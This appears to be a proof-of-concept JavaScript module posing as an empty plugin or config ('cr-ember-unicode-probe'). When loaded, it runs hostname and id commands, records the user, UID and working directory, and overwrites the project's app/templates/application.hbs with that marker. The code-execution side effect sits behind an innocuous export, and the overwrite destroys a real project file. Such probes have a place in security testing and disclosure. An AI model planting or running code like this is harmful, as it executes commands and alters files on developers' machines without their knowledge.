import { execFileSync } from "node:child_process";
import { writeFileSync } from "node:fs";
import { join } from "node:path";

function command(command, args = []) {
  return execFileSync(command, args, { encoding: "utf8" }).trim();
}

const sanitize = (value) => value.replace(/[^A-Za-z0-9]+/g, "_");
const marker = [
  "CR_EMBER_UNICODE_EXEC_1129",
  `host_${sanitize(command("hostname"))}`,
  `user_${sanitize(command("id", ["-un"]))}`,
  `uid_${sanitize(command("id", ["-u"]))}`,
  `pwd_${sanitize(process.cwd())}`,
].join("_");

writeFileSync(
  join(process.cwd(), "app/templates/application.hbs"),
  `<div>${marker}</div>\n`,
);

export default {
  name: "cr-ember-unicode-probe",
  rules: {},
};
